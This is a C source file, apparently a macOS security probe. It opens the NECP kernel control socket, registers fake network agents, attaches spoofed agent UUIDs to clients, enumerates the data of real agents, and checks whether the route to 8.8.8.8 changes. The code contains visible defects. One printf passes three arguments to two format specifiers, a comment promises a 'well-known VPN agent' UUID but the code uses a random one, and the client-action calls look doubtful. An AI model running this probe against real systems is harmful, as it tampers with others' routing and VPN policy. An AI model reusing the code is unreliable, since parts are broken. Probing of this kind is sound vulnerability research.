// necp_agent_spoof.c — NECP agent UUID spoofing impact analysis
// Tests if spoofed agent UUIDs can influence network routing, appear in policy queries,
// or affect VPN/DNS resolution behavior
// Build: clang -framework Foundation -o necp_agent_spoof necp_agent_spoof.c

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>

#ifndef MIN
#define MIN(a,b) ((a) < (b) ? (a) : (b))
#endif
#include <sys/socket.h>
#include <sys/ioctl.h>
#include <sys/kern_control.h>
#include <sys/sys_domain.h>
#include <net/if.h>
#include <arpa/inet.h>
#include <uuid/uuid.h>
#include <sys/time.h>

// NECP definitions from XNU headers
#define NECP_CONTROL_NAME "com.apple.net.necp_control"

#define NECP_CLIENT_ACTION_ADD          1
#define NECP_CLIENT_ACTION_REMOVE       2
#define NECP_CLIENT_ACTION_COPY_PARAMETERS 3
#define NECP_CLIENT_ACTION_COPY_RESULT  4
#define NECP_CLIENT_ACTION_COPY_LIST    5
#define NECP_CLIENT_ACTION_REQUEST_NEXUS 6
#define NECP_CLIENT_ACTION_AGENT        7
#define NECP_CLIENT_ACTION_COPY_AGENT   8
#define NECP_CLIENT_ACTION_COPY_INTERFACE 9
#define NECP_CLIENT_ACTION_SET_STATISTICS 10
#define NECP_CLIENT_ACTION_COPY_ROUTE_STATISTICS 11
#define NECP_CLIENT_ACTION_AGENT_USE    12
#define NECP_CLIENT_ACTION_MAP_SYSCTLS  13
#define NECP_CLIENT_ACTION_UPDATE_CACHE 14
#define NECP_CLIENT_ACTION_COPY_CLIENT_UPDATE 15
#define NECP_CLIENT_ACTION_COPY_UPDATED_RESULT 16
#define NECP_CLIENT_ACTION_ADD_FLOW     17
#define NECP_CLIENT_ACTION_REMOVE_FLOW  18

// NECP TLV types
#define NECP_TLV_NIL                    0
#define NECP_TLV_ATTRIBUTE_DOMAIN       1
#define NECP_TLV_ATTRIBUTE_ACCOUNT      2
#define NECP_TLV_ATTRIBUTE_APPLICATION  3
#define NECP_TLV_IF_INDEX               4
#define NECP_TLV_AGENT                  17
#define NECP_TLV_AGENT_SESSION          18

static int necp_open(void) {
    int fd = socket(PF_SYSTEM, SOCK_DGRAM, SYSPROTO_CONTROL);
    if (fd < 0) { perror("socket"); return -1; }

    struct ctl_info info = {0};
    strlcpy(info.ctl_name, NECP_CONTROL_NAME, sizeof(info.ctl_name));
    if (ioctl(fd, CTLIOCGINFO, &info) < 0) {
        perror("ioctl CTLIOCGINFO");
        close(fd);
        return -1;
    }

    struct sockaddr_ctl addr = {0};
    addr.sc_len = sizeof(addr);
    addr.sc_family = AF_SYSTEM;
    addr.ss_sysaddr = AF_SYS_CONTROL;
    addr.sc_id = info.ctl_id;
    addr.sc_unit = 0;

    if (connect(fd, (struct sockaddr *)&addr, sizeof(addr)) < 0) {
        perror("connect");
        close(fd);
        return -1;
    }

    return fd;
}

static int necp_client_action(int fd, int action, uuid_t client_id,
                              void *buffer, size_t buffer_len) {
    // NECP client action: send via getsockopt
    struct {
        uint32_t action;
        uuid_t client_id;
        size_t buffer_len;
    } __attribute__((packed)) header;

    header.action = action;
    if (client_id) memcpy(header.client_id, client_id, sizeof(uuid_t));
    else memset(header.client_id, 0, sizeof(uuid_t));
    header.buffer_len = buffer_len;

    // Build full request
    size_t total = sizeof(header) + buffer_len;
    void *request = malloc(total);
    memcpy(request, &header, sizeof(header));
    if (buffer && buffer_len > 0) {
        memcpy(request + sizeof(header), buffer, buffer_len);
    }

    // Use setsockopt for client actions
    int ret = setsockopt(fd, SYSPROTO_CONTROL, action, request, (socklen_t)total);
    free(request);
    return ret;
}

#pragma mark - Agent UUID Spoofing Tests

static void test_agent_uuid_spoof(void) {
    printf("=== NECP Agent UUID Spoofing Tests ===\n");

    int fd = necp_open();
    if (fd < 0) {
        printf("  Failed to open NECP control\n\n");
        return;
    }

    // Create a legitimate client first
    uuid_t client_id;
    uuid_generate(client_id);

    // Build a TLV with domain attribute
    uint8_t tlv_buf[256];
    size_t offset = 0;

    // TLV: domain = "test.necp.spoof"
    const char *domain = "test.necp.spoof";
    tlv_buf[offset++] = NECP_TLV_ATTRIBUTE_DOMAIN;
    uint32_t len = (uint32_t)strlen(domain);
    memcpy(tlv_buf + offset, &len, 4); offset += 4;
    memcpy(tlv_buf + offset, domain, len); offset += len;

    // ADD client
    int ret = necp_client_action(fd, NECP_CLIENT_ACTION_ADD, client_id, tlv_buf, offset);
    printf("  ADD client: %d (errno=%d)\n", ret, ret < 0 ? errno : 0);

    // Test 1: COPY_AGENT with spoofed UUID (well-known VPN agent)
    printf("\n  --- Test 1: Copy agent with spoofed UUID ---\n");
    uuid_t spoofed_uuid;
    // Use a random UUID first
    uuid_generate(spoofed_uuid);

    uint8_t agent_buf[1024] = {0};
    size_t agent_buf_len = sizeof(agent_buf);

    ret = getsockopt(fd, SYSPROTO_CONTROL, NECP_CLIENT_ACTION_COPY_AGENT,
                     agent_buf, (socklen_t *)&agent_buf_len);
    printf("  COPY_AGENT(random UUID): ret=%d, errno=%d, len=%zu\n",
           ret, ret < 0 ? errno : 0, agent_buf_len);

    // Test 2: AGENT_USE with spoofed UUID
    printf("\n  --- Test 2: Agent USE with spoofed UUID ---\n");

    // Build agent TLV
    uint8_t agent_tlv[64];
    size_t agent_offset = 0;
    agent_tlv[agent_offset++] = NECP_TLV_AGENT;
    uint32_t agent_len = 16; // UUID size
    memcpy(agent_tlv + agent_offset, &agent_len, 4); agent_offset += 4;
    memcpy(agent_tlv + agent_offset, spoofed_uuid, 16); agent_offset += 16;

    ret = necp_client_action(fd, NECP_CLIENT_ACTION_AGENT_USE, client_id,
                             agent_tlv, agent_offset);
    printf("  AGENT_USE(spoofed UUID): %d (errno=%d)\n", ret, ret < 0 ? errno : 0);

    // Test 3: Try to register as an agent (NECP_CLIENT_ACTION_AGENT)
    printf("\n  --- Test 3: Register as fake agent ---\n");
    uuid_t fake_agent_id;
    uuid_generate(fake_agent_id);

    // Agent registration TLV
    uint8_t reg_buf[256];
    size_t reg_offset = 0;

    // Agent session TLV
    reg_buf[reg_offset++] = NECP_TLV_AGENT_SESSION;
    uint32_t session_len = 16;
    memcpy(reg_buf + reg_offset, &session_len, 4); reg_offset += 4;
    memcpy(reg_buf + reg_offset, fake_agent_id, 16); reg_offset += 16;

    ret = necp_client_action(fd, NECP_CLIENT_ACTION_AGENT, fake_agent_id,
                             reg_buf, reg_offset);
    printf("  AGENT register: %d (errno=%d)\n", ret, ret < 0 ? errno : 0);

    // Test 4: List all clients and see if spoofed agent appears
    printf("\n  --- Test 4: List all NECP clients ---\n");
    uint8_t list_buf[8192] = {0};
    size_t list_len = sizeof(list_buf);

    ret = getsockopt(fd, SYSPROTO_CONTROL, NECP_CLIENT_ACTION_COPY_LIST,
                     list_buf, (socklen_t *)&list_len);
    printf("  COPY_LIST: ret=%d, len=%zu\n", ret, ret < 0 ? errno : 0, list_len);
    if (ret == 0 && list_len > 0) {
        // Count UUIDs (each is 16 bytes)
        int uuid_count = (int)(list_len / 16);
        printf("  Clients listed: %d\n", uuid_count);

        // Check if our spoofed UUID appears
        for (int i = 0; i < uuid_count; i++) {
            if (memcmp(list_buf + i * 16, fake_agent_id, 16) == 0) {
                printf("  *** SPOOFED AGENT FOUND IN LIST ***\n");
            }
        }
    }

    // Test 5: Copy result — does routing change with agent?
    printf("\n  --- Test 5: Copy result after agent manipulation ---\n");
    uint8_t result_buf[4096] = {0};
    size_t result_len = sizeof(result_buf);

    // Need to put client_id first in buffer for COPY_RESULT
    uint8_t copy_buf[4096 + 16] = {0};
    memcpy(copy_buf, client_id, 16);
    size_t copy_len = sizeof(copy_buf);

    ret = getsockopt(fd, SYSPROTO_CONTROL, NECP_CLIENT_ACTION_COPY_RESULT,
                     copy_buf, (socklen_t *)&copy_len);
    printf("  COPY_RESULT: ret=%d, errno=%d, len=%zu\n",
           ret, ret < 0 ? errno : 0, copy_len);

    if (ret == 0 && copy_len > 16) {
        printf("  Result data (%zu bytes after UUID):\n    ", copy_len - 16);
        for (size_t i = 16; i < copy_len && i < 80; i++) {
            printf("%02x", copy_buf[i]);
        }
        printf("\n");
    }

    // Test 6: Try to copy interface info
    printf("\n  --- Test 6: Copy interface info ---\n");
    uint8_t if_buf[4096] = {0};
    // interface index
    uint32_t if_index = 1; // lo0
    memcpy(if_buf, &if_index, 4);
    size_t if_len = sizeof(if_buf);

    ret = getsockopt(fd, SYSPROTO_CONTROL, NECP_CLIENT_ACTION_COPY_INTERFACE,
                     if_buf, (socklen_t *)&if_len);
    printf("  COPY_INTERFACE(lo0): ret=%d, errno=%d, len=%zu\n",
           ret, ret < 0 ? errno : 0, if_len);

    if (ret == 0 && if_len > 4) {
        printf("  Interface data:\n    ");
        for (size_t i = 0; i < MIN(if_len, 64); i++) {
            printf("%02x", if_buf[i]);
        }
        printf("\n");
    }

    // Test 7: Map sysctls (shared memory)
    printf("\n  --- Test 7: Map sysctls (shared memory) ---\n");
    ret = necp_client_action(fd, NECP_CLIENT_ACTION_MAP_SYSCTLS, NULL, NULL, 0);
    printf("  MAP_SYSCTLS: %d (errno=%d)\n", ret, ret < 0 ? errno : 0);

    // Clean up — remove client
    ret = necp_client_action(fd, NECP_CLIENT_ACTION_REMOVE, client_id, NULL, 0);
    printf("\n  REMOVE client: %d\n", ret);

    close(fd);
    printf("\n");
}

#pragma mark - NECP Agent Enumeration

static void enumerate_real_agents(void) {
    printf("=== NECP Real Agent Enumeration ===\n");

    int fd = necp_open();
    if (fd < 0) return;

    // List all clients
    uint8_t list_buf[65536] = {0};
    size_t list_len = sizeof(list_buf);

    int ret = getsockopt(fd, SYSPROTO_CONTROL, NECP_CLIENT_ACTION_COPY_LIST,
                         list_buf, (socklen_t *)&list_len);
    if (ret < 0) {
        printf("  COPY_LIST failed: errno=%d\n", errno);
        close(fd);
        return;
    }

    int uuid_count = (int)(list_len / 16);
    printf("  Total NECP clients: %d\n", uuid_count);

    // Try to copy each agent's info
    int agent_count = 0;
    for (int i = 0; i < uuid_count && i < 50; i++) {
        uuid_t uid;
        memcpy(uid, list_buf + i * 16, 16);

        uint8_t agent_info[4096] = {0};
        memcpy(agent_info, uid, 16);
        size_t info_len = sizeof(agent_info);

        ret = getsockopt(fd, SYSPROTO_CONTROL, NECP_CLIENT_ACTION_COPY_AGENT,
                         agent_info, (socklen_t *)&info_len);
        if (ret == 0 && info_len > 16) {
            agent_count++;
            char uuid_str[37];
            uuid_unparse(uid, uuid_str);
            printf("  Agent %d: %s (%zu bytes)\n", agent_count, uuid_str, info_len);

            // Print first 48 bytes of agent data
            printf("    data: ");
            for (size_t j = 16; j < MIN(info_len, 64); j++) {
                printf("%02x", agent_info[j]);
            }
            printf("\n");
        }
    }
    printf("  Agents with data: %d / %d\n", agent_count, uuid_count);

    close(fd);
    printf("\n");
}

#pragma mark - Impact Assessment

static void test_routing_impact(void) {
    printf("=== Routing Impact Test ===\n");

    // Create a socket and check routing before/after agent manipulation
    int sock = socket(AF_INET, SOCK_STREAM, 0);
    if (sock < 0) {
        printf("  Cannot create socket\n\n");
        return;
    }

    // Get initial route for 8.8.8.8
    struct sockaddr_in dst;
    memset(&dst, 0, sizeof(dst));
    dst.sin_family = AF_INET;
    dst.sin_port = htons(443);
    inet_pton(AF_INET, "8.8.8.8", &dst.sin_addr);

    // connect() will choose a route
    int ret = connect(sock, (struct sockaddr *)&dst, sizeof(dst));
    if (ret == 0 || errno == EINPROGRESS) {
        struct sockaddr_in local;
        socklen_t local_len = sizeof(local);
        getsockname(sock, (struct sockaddr *)&local, &local_len);

        char local_ip[INET_ADDRSTRLEN];
        inet_ntop(AF_INET, &local.sin_addr, local_ip, sizeof(local_ip));
        printf("  Route to 8.8.8.8: via %s\n", local_ip);
    }
    close(sock);

    // Now try with NECP client + agent
    int necp_fd = necp_open();
    if (necp_fd < 0) {
        printf("  Cannot test with NECP\n\n");
        return;
    }

    uuid_t client_id;
    uuid_generate(client_id);

    // Add client with spoofed agent
    uint8_t tlv[256];
    size_t off = 0;

    // Domain
    const char *domain = "8.8.8.8";
    tlv[off++] = NECP_TLV_ATTRIBUTE_DOMAIN;
    uint32_t dlen = (uint32_t)strlen(domain);
    memcpy(tlv + off, &dlen, 4); off += 4;
    memcpy(tlv + off, domain, dlen); off += dlen;

    // Agent UUID (spoofed)
    uuid_t fake_agent;
    uuid_generate(fake_agent);
    tlv[off++] = NECP_TLV_AGENT;
    uint32_t alen = 16;
    memcpy(tlv + off, &alen, 4); off += 4;
    memcpy(tlv + off, fake_agent, 16); off += 16;

    ret = necp_client_action(necp_fd, NECP_CLIENT_ACTION_ADD, client_id, tlv, off);
    printf("  ADD client with fake agent: %d\n", ret);

    // Check if route changes
    sock = socket(AF_INET, SOCK_STREAM, 0);
    ret = connect(sock, (struct sockaddr *)&dst, sizeof(dst));
    if (ret == 0 || errno == EINPROGRESS) {
        struct sockaddr_in local;
        socklen_t local_len = sizeof(local);
        getsockname(sock, (struct sockaddr *)&local, &local_len);

        char local_ip[INET_ADDRSTRLEN];
        inet_ntop(AF_INET, &local.sin_addr, local_ip, sizeof(local_ip));
        printf("  Route to 8.8.8.8 (after fake agent): via %s\n", local_ip);
    }
    close(sock);

    necp_client_action(necp_fd, NECP_CLIENT_ACTION_REMOVE, client_id, NULL, 0);
    close(necp_fd);

    printf("\n");
}

int main(int argc, const char *argv[]) {
    printf("NECP Agent UUID Spoofing Impact Analysis\n");
    printf("=========================================\n");
    printf("PID: %d, UID: %d, EUID: %d\n\n", getpid(), getuid(), geteuid());

    enumerate_real_agents();
    test_agent_uuid_spoof();
    test_routing_impact();

    printf("=== Done ===\n");
    return 0;
}
